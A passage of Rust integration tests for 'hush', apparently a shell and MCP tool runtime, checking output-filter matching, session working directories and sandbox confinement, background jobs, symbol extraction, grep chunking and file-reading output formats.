            combined: git_out.into(),
            lines: git_out.lines().map(str::to_string).collect(),
            cwd: cwd.display().to_string(),
            exit_code: 0,
            duration_ms: 12,
            builtin: false,
            max_chars: 16384,
        },
        &cwd,
    )
    .unwrap();
    assert_eq!(res.filter_name, "default.js", "git commit mentioning dotnet test must not match dotnet.js");
    assert!(res.text.contains("[main 1a2b3c4]"), "commit hash line must be preserved");

    // 2. Quoted args mentioning cargo/pytest/npm/ps1 must not match any language filter (all via JS)
    let quoted_cmd = r#"git commit -m "cargo test && pytest && npm run build && build.ps1 && msbuild""#;
    let quoted_in = JsFilterInput {
        cmd: quoted_cmd.into(),
        stdout: "[main 1a2b3c4] msg\n".into(),
        stderr: String::new(),
        combined: "[main 1a2b3c4] msg\n".into(),
        lines: vec!["[main 1a2b3c4] msg".into()],
        cwd: cwd.display().to_string(),
        exit_code: 0,
        duration_ms: 10,
        builtin: false,
        max_chars: 16384,
    };
    for &(name, src) in hush::jsfilter::EMBEDDED_JS_FILTERS {
        if matches!(name, "default.js" | "builtin.js") { continue; }
        assert!(eval_single_js_filter(name, src, &quoted_in, 500).unwrap().is_none(), "{} should not match git commit", name);
    }

    // 3. Real chained / env-prefixed / quoted-exe commands MUST still match their JS filter
    let check_match = |filter_name: &str, cmd: &str, body: &str| {
        let src = hush::jsfilter::EMBEDDED_JS_FILTERS.iter().find(|(n, _)| *n == filter_name).unwrap().1;
        let inp = JsFilterInput {
            cmd: cmd.into(),
            stdout: body.into(),
            stderr: String::new(),
            combined: body.into(),
            lines: body.lines().map(str::to_string).collect(),
            cwd: cwd.display().to_string(),
            exit_code: 0,
            duration_ms: 10,
            builtin: false,
            max_chars: 16384,
        };
        assert!(eval_single_js_filter(filter_name, src, &inp, 500).unwrap().is_some(), "{} should match `{}`", filter_name, cmd);
    };
    check_match("dotnet.js", "cd sub && dotnet test Foo.csproj", "Passed! - Failed: 0, Passed: 3\n");
    check_match("dotnet.js", r#"& "C:\Program Files\dotnet\dotnet.exe" build"#, "Build succeeded.\n");
    check_match("cargo.js", "RUST_LOG=debug cargo +nightly test --lib", "test result: ok. 5 passed; 0 failed\n");
    check_match("powershell.js", r#"pwsh -NoProfile -File scripts/dev-win.ps1 -Test"#, "Tests completed in 1s\nPassed: 5, Failed: 0\n");

    // 4. QuickJS filter (filters/dotnet.js) also respects ctx.commands
    let dotnet_js = include_str!("../filters/dotnet.js");
    let js_input = JsFilterInput {
        cmd: git_cmd.into(),
        stdout: git_out.into(),
        stderr: String::new(),
        combined: git_out.into(),
        lines: git_out.lines().map(str::to_string).collect(),
        cwd: cwd.display().to_string(),
        exit_code: 0,
        duration_ms: 10,
        builtin: false,
        max_chars: 16384,
    };
    assert!(eval_single_js_filter("dotnet.js", dotnet_js, &js_input, 200).unwrap().is_none());
}

#[test]
fn test_unknown_flags_rejected_with_hint() {
    use hush::args::{CMD_CAT, CMD_FIND};

    let err_find = CMD_FIND
        .parse(&["../Vizra.Plugins".into(), "--unknown-flag".into(), "2".into()])
        .unwrap_err();
    assert!(err_find.message.contains("unknown flag '--unknown-flag'"), "got: {}", err_find.message);

    let err_cat = CMD_CAT
        .parse(&["--lines".into(), "1-10".into(), "Cargo.toml".into()])
        .unwrap_err();
    assert!(err_cat.message.contains("unknown flag '--lines'"), "got: {}", err_cat.message);

    // Typo suggestion
    let err_typo = CMD_FIND.parse(&["--deph".into(), "2".into()]).unwrap_err();
    assert!(err_typo.message.contains("did you mean '-d'"), "got: {}", err_typo.message);

    // Misplaced global option
    let err_global = CMD_FIND.parse(&["--cwd".into(), "sub".into()]).unwrap_err();
    assert!(err_global.message.contains("must precede the subcommand"), "got: {}", err_global.message);

    // `--` separator still allows paths starting with `-`
    let ok_sep = CMD_CAT.parse(&["--".into(), "-weird.txt".into()]).unwrap();
    assert_eq!(ok_sep.pos(), &["-weird.txt".to_string()]);
}

#[test]
fn test_mcp_session_cwd_cd_roots_and_sandbox() {
    use hush::mcp::handle_jsonrpc_request_with_session;
    use hush::mcp::tools::{file_uri_to_path, McpToolRuntime};

    let dir = temp_dir("session_cwd");
    let sub_a = dir.join("repo_a");
    let sub_b = dir.join("repo_b");
    fs::create_dir_all(&sub_a).unwrap();
    fs::create_dir_all(&sub_b).unwrap();
    fs::write(sub_a.join("a.txt"), "hello from repo_a\n").unwrap();
    fs::write(sub_b.join("b.txt"), "hello from repo_b\n").unwrap();

    let rt = McpToolRuntime::new(
        dir.clone(),
        None,
        false,
        std::sync::Arc::new(hush::sandbox::McpExecPolicy::default()),
        dir.join(".hush_hist").display().to_string(),
        std::sync::Arc::new(hush::mcp::audit::McpAuditLogger::stderr()),
    );

    // 1. Session A calls hush_meta(action="cd", cwd="repo_a")
    let cd_resp = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 1, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["cd", "repo_a"] } }
        }),
        None,
        "stdio",
        Some("sess-a"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(cd_resp["result"]["isError"], false);
    assert!(cd_resp["result"]["content"][0]["text"].as_str().unwrap().contains("repo_a"));

    // 2. Session A can read "a.txt" directly without passing cwd
    let cat_a = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 2, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["cat", "a.txt"] } }
        }),
        None,
        "stdio",
        Some("sess-a"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(cat_a["result"]["isError"], false);
    assert!(cat_a["result"]["content"][0]["text"].as_str().unwrap().contains("hello from repo_a"));

    // 3. Session A can still access sibling repo_b via relative "../repo_b/b.txt" (still inside mcp_root)
    let cat_b = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 3, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["cat", "../repo_b/b.txt"] } }
        }),
        None,
        "stdio",
        Some("sess-a"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(cat_b["result"]["isError"], false);
    assert!(cat_b["result"]["content"][0]["text"].as_str().unwrap().contains("hello from repo_b"));

    // 4. Session B is isolated and remains at mcp_root
    let status_b = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 4, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["status"] } }
        }),
        None,
        "stdio",
        Some("sess-b"),
        None,
        None,
    )
    .unwrap();
    assert!(!status_b["result"]["content"][0]["text"].as_str().unwrap().contains("repo_a"));

    // 5. Sandbox escape via cd is rejected under strict default sandbox policy
    let mut strict_rt = rt.clone();
    strict_rt.sandbox_policy = hush::sandbox::SandboxPolicy::from_root(
        rt.workspace_root.clone(),
        &hush::sandbox::UserSandboxConfig::default(),
    );
    let esc = strict_rt.set_session_cwd("sess-a", "../..");
    assert!(esc.is_err(), "cd escaping mcp_root must fail");

    // 6. Standard MCP file:// URI parsing + roots application
    assert_eq!(file_uri_to_path("file:///C:/work/my%20repo"), Some(PathBuf::from("C:/work/my repo")));
    assert_eq!(file_uri_to_path("file:///home/dev/proj"), Some(PathBuf::from("/home/dev/proj")));
    let sub_b_uri = format!(
        "file:///{}",
        sub_b.display().to_string().replace('\\', "/").trim_start_matches('/')
    );
    assert!(rt.set_session_cwd_from_file_uri("sess-b", &sub_b_uri).is_some());
    assert_eq!(rt.effective_session_cwd(Some("sess-b")).file_name().unwrap(), "repo_b");

    // 7. Resetting session cwd with empty string restores mcp_root
    rt.set_session_cwd("sess-a", "").unwrap();
    assert_eq!(rt.effective_session_cwd(Some("sess-a")), dir);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_mcp_background_jobs_run_poll_list_and_kill() {
    use hush::mcp::handle_jsonrpc_request_with_session;
    use hush::mcp::tools::McpToolRuntime;

    let dir = temp_dir("bg_jobs");
    let rt = McpToolRuntime::new(
        dir.clone(),
        None,
        false,
        std::sync::Arc::new(hush::sandbox::McpExecPolicy::default()),
        dir.join(".hush_hist").display().to_string(),
        std::sync::Arc::new(hush::mcp::audit::McpAuditLogger::stderr()),
    );

    // 1. Start a fast command with wait_sec=5 -> completes cleanly and returns filtered output
    let r1 = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 1, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "command": "echo BG_HELLO_42", "wait_sec": 5 } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(r1["result"]["isError"], false);
    let t1 = r1["result"]["content"][0]["text"].as_str().unwrap();
    assert!(t1.contains("status: exited"), "got: {}", t1);
    assert!(t1.contains("BG_HELLO_42"), "got: {}", t1);

    // 2. Start a longer command in background -> returns immediately with job_id, then kill it
    let sleep_cmd = if cfg!(windows) { "pwsh -NoProfile -Command \"Start-Sleep -Seconds 30\"" } else { "sleep 30" };
    let r2 = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 2, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "command": sleep_cmd, "background": true } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(r2["result"]["isError"], false);
    let t2 = r2["result"]["content"][0]["text"].as_str().unwrap();
    assert!(t2.contains("job_id: job_2"), "got: {}", t2);
    assert!(t2.contains("status: running"), "got: {}", t2);

    // 3. List jobs shows both job_1 and job_2
    let list_r = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 3, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["jobs", "list"] } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    let list_t = list_r["result"]["content"][0]["text"].as_str().unwrap();
    assert!(list_t.contains("job_1") && list_t.contains("job_2"), "got: {}", list_t);

    // 4. Readonly runtime rejects jobs kill
    let ro_rt = McpToolRuntime { readonly: true, ..rt.clone() };
    let ro_kill = handle_jsonrpc_request_with_session(
        &ro_rt,
        &json!({
            "jsonrpc": "2.0", "id": 4, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["jobs", "kill", "job_2"] } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(ro_kill["result"]["isError"], true);

    // 5. Kill job_2 cleanly terminates it
    let kill_r = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 5, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["jobs", "kill", "job_2"] } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(kill_r["result"]["isError"], false);
    let kill_t = kill_r["result"]["content"][0]["text"].as_str().unwrap();
    assert!(kill_t.contains("status: killed"), "got: {}", kill_t);

    // 6. Non-zero exit code in hush returns normal tool result (isError=false) with [exit_code=N]
    let fail_cmd = if cfg!(windows) { "pwsh -NoProfile -Command \"Write-Output 'boom'; exit 2\"" } else { "sh -c \"echo boom; exit 2\"" };
    let fail_r = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 6, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "command": fail_cmd } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(fail_r["result"]["isError"], false, "completed external command with non-zero exit must set isError=false");
    let fail_t = fail_r["result"]["content"][0]["text"].as_str().unwrap();
    assert!(fail_t.contains("[exit_code=2]"), "got: {}", fail_t);

    // 7. MCP-mode footer hints use hush(argv=["history", ...]) instead of CLI `hush history ...`
    let mcp_footer = hush::denoise::format_single_footer_for("cargo test", "cargo.js", "abc123", 500, true, true, false, true, false);
    assert!(mcp_footer.contains("exec(argv=[\"history\""), "got: {}", mcp_footer);
    assert!(!mcp_footer.contains("hush history"), "MCP footer must not suggest CLI hush history: {}", mcp_footer);
    let cli_footer = hush::denoise::format_single_footer_for("cargo test", "cargo.js", "abc123", 500, true, true, false, false, false);
    let dbg_footer = hush::denoise::format_single_footer_for("cargo test", "cargo.js", "abc123", 500, true, true, false, true, true);
    assert!(!dbg_footer.contains("[HUSH-DEBUG:"), "debug mode must not inject banner noise:\n{}", dbg_footer);
    assert_eq!(dbg_footer, mcp_footer);
    assert!(cli_footer.contains("hush history cat"), "got: {}", cli_footer);

    // 8. MCP context sets mcp_mode=true and HUSH_IN_MCP=1; status works via hush(argv=["status"])
    let mcp_ctx = rt.build_exec_context_with_session(Some("sess-bg"), false, None, 0, false);
    assert!(mcp_ctx.opts.mcp_mode);
    assert_eq!(mcp_ctx.opts.env.get("HUSH_IN_MCP").map(String::as_str), Some("1"));
    let st_r = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 7, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["status"] } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    let st_t = st_r["result"]["content"][0]["text"].as_str().unwrap();
    assert!(st_t.contains("OK"), "got: {}", st_t);

    // 9. MCP history missing args returns usage error
    let hg_err = handle_jsonrpc_request_with_session(
        &rt,
        &json!({
            "jsonrpc": "2.0", "id": 8, "method": "tools/call",
            "params": { "name": "exec", "arguments": { "argv": ["history", "grep"] } }
        }),
        None,
        "stdio",
        Some("sess-bg"),
        None,
        None,
    )
    .unwrap();
    assert_eq!(hg_err["result"]["isError"], true);

    // 10. MCP process_output does not emit CLI view-flag position hint
    let mcp_den = hush::denoise::process_output(hush::denoise::OutputRequest {
        command: "git status --full",
        stdout: "",
        stderr: "error: unknown option `full'",
        cwd: &dir.display().to_string(),
        exit_code: 129,
        duration_ms: 5,
        builtin: false,
        opts: &mcp_ctx.opts,
        source_tag: "mcp",
        record_stats: false,
    });
    assert!(!mcp_den.text.contains("hush view flags must come before"), "got: {}", mcp_den.text);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_persistent_quickjs_and_custom_symbol_override() {
    use hush::symbols::{extract_symbols_for_lines, persistent_js_init_count};

    let dir = temp_dir("sym_override");
    let rs_lines = vec![
        "pub fn alpha(x: i32) -> i32 {",
        "    x + 1",
        "}",
    ];
    let r1 = extract_symbols_for_lines(&dir, "a.rs", "rs", &rs_lines);
    let init_after_first = persistent_js_init_count();
    assert!(init_after_first >= 1);
    assert!(r1.has_plugin);
    assert_eq!(r1.symbols.len(), 1);
    assert_eq!(r1.symbols[0].kind, "fn");
    assert_eq!((r1.symbols[0].line, r1.symbols[0].end_line), (1, 3));

    // Repeated calls on the same thread must reuse the persistent QuickJS Runtime + Context.
    for _ in 0..5 {
        let r = extract_symbols_for_lines(&dir, "a.rs", "rs", &rs_lines);
        assert_eq!(r.symbols.len(), 1);
    }
    assert_eq!(persistent_js_init_count(), init_after_first, "QuickJS runtime should be reused on the same thread");

    // Custom <cwd>/.hush/symbols/*.js overrides built-in rs.js
    let sym_dir = dir.join(".hush").join("symbols");
    fs::create_dir_all(&sym_dir).unwrap();
    let custom_js = sym_dir.join("override_rs.js");
    fs::write(
        &custom_js,
        r#"
const extensions = ["rs"];
const aliases = { myfn: ["custom_fn"] };
const defaults = { ref: { before: 1, after: 1 }, def: { before: 0, maxLines: 20, fallbackAfter: 5 } };
function extract(ctx) {
  const out = [];
  for (let i = 0; i < ctx.lines.length; i++) {
    if (ctx.lines[i].includes("fn ")) {
      out.push({ kind: "custom_fn", level: 1, line: i + 1, endLine: i + 2, signature: "CUSTOM:" + ctx.lines[i].trim() });
    }
  }
  return out;
}
"#,
    )
    .unwrap();

    let r_custom = extract_symbols_for_lines(&dir, "a.rs", "rs", &rs_lines);
    assert!(r_custom.has_plugin);
    assert_eq!(r_custom.symbols.len(), 1);
    assert_eq!(r_custom.symbols[0].kind, "custom_fn");
    assert_eq!(r_custom.symbols[0].end_line, 2);
    assert!(r_custom.symbols[0].signature.starts_with("CUSTOM:"));
    assert_eq!(r_custom.resolve_kind_targets("myfn"), vec!["custom_fn".to_string()]);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_builtin_symbols_md_cs_rs_py() {
    use hush::symbols::extract_symbols_for_lines;

    let dir = temp_dir("sym_builtins");

    // 1. symbols/md.js: h1/h2/h3, fenced code block ignored, exact section boundaries, header alias
    let md_lines = vec![
        "# Root Title",
        "Intro line.",
        "",
        "## Section A",
        "Body A1",
        "```md",
        "## Not A Heading",
        "```",
        "### Sub A1",
        "Sub body",
        "",
        "## Section B",
        "Body B1",
        "",
    ];
    let md = extract_symbols_for_lines(&dir, "doc.md", "md", &md_lines);
    assert!(md.has_plugin);
    assert_eq!(md.resolve_kind_targets("header"), vec!["h1", "h2", "h3"]);
    assert_eq!(md.symbols.len(), 4, "fenced heading must be ignored: {:?}", md.symbols);
    assert_eq!((md.symbols[0].kind.as_str(), md.symbols[0].line, md.symbols[0].end_line), ("h1", 1, 13));
    assert_eq!((md.symbols[1].kind.as_str(), md.symbols[1].line, md.symbols[1].end_line), ("h2", 4, 10));
    assert_eq!((md.symbols[2].kind.as_str(), md.symbols[2].line, md.symbols[2].end_line), ("h3", 9, 10));
    assert_eq!((md.symbols[3].kind.as_str(), md.symbols[3].line, md.symbols[3].end_line), ("h2", 12, 13));

    // 2. symbols/cs.js: namespace, class, method + aliases
    let cs_lines = vec![
        "namespace Demo.App {",
        "    public class Calculator {",
        "        public int Add(int a, int b) {",
        "            return a + b;",
        "        }",
        "    }",
        "}",
    ];
    let cs = extract_symbols_for_lines(&dir, "Calc.cs", "cs", &cs_lines);
    assert!(cs.has_plugin);
    assert_eq!(cs.resolve_kind_targets("fn"), vec!["method"]);
    assert!(cs.symbols.iter().any(|s| s.kind == "class" && s.line == 2 && s.end_line == 6));
    assert!(cs.symbols.iter().any(|s| s.kind == "method" && s.line == 3 && s.end_line == 5));

    // 3. symbols/rs.js: struct + fn
    let rs_lines = vec![
        "pub struct Point {",
        "    pub x: i32,",
        "    pub y: i32,",
        "}",
        "pub fn norm(p: &Point) -> i32 {",
        "    p.x + p.y",
        "}",
    ];
    let rs = extract_symbols_for_lines(&dir, "pt.rs", "rs", &rs_lines);
    assert!(rs.has_plugin);
    assert!(rs.symbols.iter().any(|s| s.kind == "struct" && s.line == 1 && s.end_line == 4));
    assert!(rs.symbols.iter().any(|s| s.kind == "fn" && s.line == 5 && s.end_line == 7));

    // 4. symbols/py.js: class + def, fn alias -> def
    let py_lines = vec![
        "class Worker:",
        "    def run(self, x):",
        "        y = x + 1",
        "        return y",
        "",
        "def helper():",
        "    return 42",
    ];
    let py = extract_symbols_for_lines(&dir, "worker.py", "py", &py_lines);
    assert!(py.has_plugin);
    assert_eq!(py.resolve_kind_targets("fn"), vec!["def"]);
    assert!(py.symbols.iter().any(|s| s.kind == "class" && s.line == 1 && s.end_line == 4));
    assert!(py.symbols.iter().any(|s| s.kind == "def" && s.line == 2 && s.end_line == 4));
    assert!(py.symbols.iter().any(|s| s.kind == "def" && s.line == 6 && s.end_line == 7));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_grep_chunks_def_priority_kind_fallback_and_explicit_context() {
    let dir = temp_dir("grep_chunks");
    fs::write(
        dir.join("a_caller.rs"),
        "fn main() {\n    let a = 1;\n    let b = compute_val(a);\n    println!(\"{}\", b);\n}\n",
    )
    .unwrap();
    fs::write(
        dir.join("z_def.rs"),
        "// top comment\n/// doc for compute_val\npub fn compute_val(x: i32) -> i32 {\n    let doubled = x * 2;\n    doubled + 1\n}\n",
    )
    .unwrap();
    fs::write(
        dir.join("script.py"),
        "def py_calc(n):\n    return n * 3\n\nres = py_calc(7)\n",
    )
    .unwrap();

    let ctx = ctx_for(&dir);

    // 1. Default kind=all: definition chunk (z_def.rs) sorted BEFORE reference chunk (a_caller.rs), pure chunk body
    let mut gopts = GrepOptions::default();
    gopts.pattern = "compute_val".into();
    let (out, val) = grep_search(&ctx, &gopts).unwrap();
    assert_eq!(val["kind"], "all");
    let def_pos = out.find("@@ z_def.rs:1-6 / 6 (match: L2,L3) @@")
        .or_else(|| out.find("@@ z_def.rs:1-6 / 6 (match: L3) @@"))
        .expect(&format!("expected def chunk header, got:\n{}", out));
    let ref_pos = out.find("@@ a_caller.rs:1-5 / 5 (match: L3) @@")
        .expect(&format!("expected ref chunk header, got:\n{}", out));
    assert!(def_pos < ref_pos, "definition chunk must be sorted above reference chunk:\n{}", out);
    assert!(!out.contains("[fn]"), "expanded chunks must not include [kind] tag:\n{}", out);
    // Pure code lines without path/line prefix
    assert!(out.contains("\npub fn compute_val(x: i32) -> i32 {\n"), "got:\n{}", out);
    assert!(!out.contains("z_def.rs:3:"), "must not have legacy path:line: prefix:\n{}", out);

    // 2. Python fn alias -> def
    let mut gpy = GrepOptions::default();
    gpy.pattern = "py_calc".into();
    gpy.kind = "fn".into();
    let (py_out, py_val) = grep_search(&ctx, &gpy).unwrap();
    assert_eq!(py_val["kind_fallback"], false);
    assert!(py_out.contains("@@ script.py:1-2 / 4 (match: L1) @@"), "got:\n{}", py_out);
    assert!(!py_out.contains("[def]"), "expanded chunks must not include [kind] tag:\n{}", py_out);
    assert!(!py_out.contains("res = py_calc(7)"), "kind=fn should exclude ref-only chunk:\n{}", py_out);

    // 3. Kind 0-match auto fallback
    let mut gfb = GrepOptions::default();
    gfb.pattern = "compute_val".into();
    gfb.kind = "class".into();
    let (fb_out, fb_val) = grep_search(&ctx, &gfb).unwrap();
    assert_eq!(fb_val["kind_fallback"], true);
    assert!(fb_out.contains("pub fn compute_val"), "fallback must still show matches:\n{}", fb_out);
    assert!(
        fb_out.contains("[note: kind 'class' had no symbol match (available for .rs:"),
        "expected fallback note, got:\n{}",
        fb_out
    );
    assert!(fb_out.contains("; showing all matches]"), "got:\n{}", fb_out);

    // 4. Explicit -C 0 with >2 hits switches to compact grouped format without def expansion
    let mut gexp = GrepOptions::default();
    gexp.pattern = "compute_val".into();
    gexp.context = 0;
    gexp.explicit_context = true;
    let (exp_out, _) = grep_search(&ctx, &gexp).unwrap();
    assert!(exp_out.contains("@@ a_caller.rs (1 match, first: L3) @@"), "got:\n{}", exp_out);
    assert!(exp_out.contains("3|    let b = compute_val(a);"), "got:\n{}", exp_out);
    assert!(!exp_out.contains("[fn]"), "explicit context should not do def expansion:\n{}", exp_out);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_map_ranges_and_mcp_cli_truncation_notice() {
    let dir = temp_dir("map_ranges");
    fs::write(dir.join("a.rs"), "pub fn alpha() -> i32 {\n    1\n}\n").unwrap();
    fs::write(dir.join("b.rs"), "pub fn beta() -> i32 {\n    2\n}\n").unwrap();

    let cli_ctx = ctx_for(&dir);
    let (cli_map, val) = build_repo_map(&cli_ctx, ".", 1, 20).unwrap();
    assert!(cli_map.contains("L1-L3 [fn]: pub fn alpha() -> i32"), "got:\n{}", cli_map);
    assert!(cli_map.contains("pass --max-files N"), "CLI map should mention --max-files N:\n{}", cli_map);
    assert_eq!(val["files"][0]["symbols"][0]["kind"], "fn");
    assert_eq!(val["files"][0]["symbols"][0]["end_line"], 3);

    let mut mcp_ctx = ctx_for(&dir);
    mcp_ctx.opts.mcp_mode = true;
    let (mcp_map, _) = build_repo_map(&mcp_ctx, ".", 1, 20).unwrap();
    assert!(mcp_map.contains("pass --max-files N"), "MCP map should mention --max-files N:\n{}", mcp_map);
    assert!(!mcp_map.contains("max_files="), "MCP map must not use stale max_files=N:\n{}", mcp_map);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_cat_soft_tip_threshold_and_slices() {
    let dir = temp_dir("cat_tip");
    let small_120: String = (1..=120).map(|i| format!("line {}\n", i)).collect();
    let big_121: String = (1..=121).map(|i| format!("line {}\n", i)).collect();
    fs::write(dir.join("small.txt"), &small_120).unwrap();
    fs::write(dir.join("big.txt"), &big_121).unwrap();

    let cli_ctx = ctx_for(&dir);
    let mut mcp_ctx = ctx_for(&dir);
    mcp_ctx.opts.mcp_mode = true;

    // <= 120 lines and > 120 lines un-sliced: zero injected [tip:] noise in both CLI and MCP
    let (s_cli, _) = read_file_lines(&cli_ctx, "small.txt", None, None, false).unwrap();
    assert!(!s_cli.contains("[tip:"), "120L file must not emit tip");
    let (b_cli, _) = read_file_lines(&cli_ctx, "big.txt", None, None, false).unwrap();
    assert!(!b_cli.contains("[tip:"), "big file must not inject tip:\n{}", b_cli);
    let (b_mcp, _) = read_file_lines(&mcp_ctx, "big.txt", None, None, false).unwrap();
    assert!(!b_mcp.contains("[tip:"), "big file in MCP must not inject tip:\n{}", b_mcp);

    // Multi-file cat redirection writes pure concatenated content (no === header, no [tip:])
    let res = hush::shell::exec_direct_chain(
        &cli_ctx,
        &ShellExecRequest {
            command: "cat small.txt big.txt > merged.txt".into(),
            shell: Some("direct".into()),
            cwd: None,
            env: HashMap::new(),
            timeout_sec: None,
        },
        None,
    ).unwrap();
    assert_eq!(res.exit_code, 0);
    let merged = fs::read_to_string(dir.join("merged.txt")).unwrap();
    assert!(!merged.contains("=== small.txt ==="), "redirected cat must not inject file header");
    assert!(!merged.contains("[tip:"), "redirected cat must not inject tip");
    assert_eq!(merged.lines().count(), 241);

    // Sliced read of > 120L file: zero tip
    let (sl1, _) = read_file_lines(&cli_ctx, "big.txt", Some(1), Some(40), false).unwrap();
    assert!(!sl1.contains("[tip:"), "sliced cat must not emit tip");
    let (sl2, _) = read_file_lines(&mcp_ctx, "big.txt:1-40", None, None, false).unwrap();
    assert!(!sl2.contains("[tip:"), "inline sliced cat must not emit tip");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_batch_step_headers_and_write_summary_format() {
    use hush::fs_ops::format_write_summary;

    let dir = temp_dir("batch_hdr_write_fmt");
    let ctx = ctx_for(&dir);

    let val = write_file_atomic(&ctx, "sample.txt", "alpha\nbeta\ngamma\n", None, false).unwrap();
    assert_eq!(val["bytes"], 17);
    assert_eq!(val["lines"], 3);
    assert!(val["sha256"].as_str().is_some_and(|s| s.len() == 64));

    let summary = format_write_summary("sample.txt", &val);
    assert_eq!(summary, "wrote sample.txt (17 bytes, 3 lines)\n");
    assert!(!summary.contains("sha256"));

    let chain = hush::shell::exec_direct_argv(
        &ctx,
        &["cat".into(), "sample.txt".into(), "&&".into(), "ls".into(), ".".into()],
        false, None, &HashMap::new(), None, None,
    ).unwrap();
    let chain_out = hush::shell::format_direct_chain_output(&ctx, &chain, "cli", false);
    assert!(chain_out.starts_with("[1] cat sample.txt\n"), "got:\n{}", chain_out);
    assert!(chain_out.contains("\n[2] ls .\n"), "expected [2] step header, got:\n{}", chain_out);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn test_grep_invalid_regex_note_ref_extension_and_stats_grep_edit_saved() {
    use hush::stats::{normalize_stat_file_key, run_stats_from_content, StatRecord};

    let dir = temp_dir("grep_polish_stats");
    fs::write(
        dir.join("callsite.rs"),
        concat!(
            "fn demo() {\n",
            "    let a = 1;\n",
            "    let val = target_call(a);\n",
            "    let msg = format!(\n",
            "        \"first {}\",\n",
            "        \"second {}\",\n",
            "        a,\n",
            "        val\n",
            "    );\n",
            "    let done = msg;\n",
            "    let single_hit = 99;\n",
            "    let after1 = 1;\n",
            "    let after2 = 2;\n",
            "    let after3 = 3;\n",
            "}\n",
        ),
    )
    .unwrap();
    let ctx = ctx_for(&dir);

    // 1. Invalid regex fallback note (not shown when fixed=true)
    let mut bad_re = GrepOptions::default();
    bad_re.pattern = "\\[{}\\]|demo".into();
    let (bad_out, bad_val) = grep_search(&ctx, &bad_re).unwrap();
    assert_eq!(bad_val["literal_fallback"], true);
    assert!(
        bad_out.contains("[note: invalid regex, fell back to literal search]"),
        "expected invalid regex fallback note, got:\n{}",
        bad_out
    );

    let mut fixed_opts = GrepOptions::default();
    fixed_opts.pattern = "\\[{}\\]".into();
    fixed_opts.fixed = true;
    let (fixed_out, _) = grep_search(&ctx, &fixed_opts).unwrap();
    assert!(!fixed_out.contains("invalid regex"), "fixed=true must not emit invalid regex note");

    // 2. Multi-line unclosed call inside ref chunk extends to closing ');' (L9), while single-line ref stays compact
    let mut ref_multi = GrepOptions::default();
    ref_multi.pattern = "target_call".into();
    let (rm_out, _) = grep_search(&ctx, &ref_multi).unwrap();
    assert!(rm_out.contains("@@ callsite.rs:1-9 / 15 (match: L3) @@"), "expected extension to L9, got:\n{}", rm_out);
    assert!(rm_out.contains("    );\n"), "got:\n{}", rm_out);
    assert!(!rm_out.contains("let done = msg;"), "must stop at closing line:\n{}", rm_out);

    let mut ref_single = GrepOptions::default();
    ref_single.pattern = "single_hit".into();
    let (rs_out, _) = grep_search(&ctx, &ref_single).unwrap();
    assert!(rs_out.contains("@@ callsite.rs:9-13 / 15 (match: L11) @@"), "single-line ref must stay compact (+2/-2), got:\n{}", rs_out);
    assert!(!rs_out.contains("after3"), "must not over-extend single-line ref:\n{}", rs_out);

    // 3. Stats: observed grep_def -> edit (without cat) counts +1 saved call; with intervening cat counts 0
    let now = chrono::Utc::now().to_rfc3339();
    let f1 = normalize_stat_file_key(&dir.join("a.rs").display().to_string());
    let f2 = normalize_stat_file_key(&dir.join("b.rs").display().to_string());
    let recs = vec![
        StatRecord { ts: now.clone(), command: "grep foo .".into(), raw_bytes: 100, out_bytes: 100, filter: "builtin.js".into(), exit_code: 0, source: "mcp".into(), batch_steps: 0, op: "grep_def".into(), files: vec![f1.clone(), f2.clone()] },
        StatRecord { ts: now.clone(), command: "hush_edit".into(), raw_bytes: 50, out_bytes: 50, filter: "hush_edit".into(), exit_code: 0, source: "mcp".into(), batch_steps: 0, op: "edit".into(), files: vec![f1] },
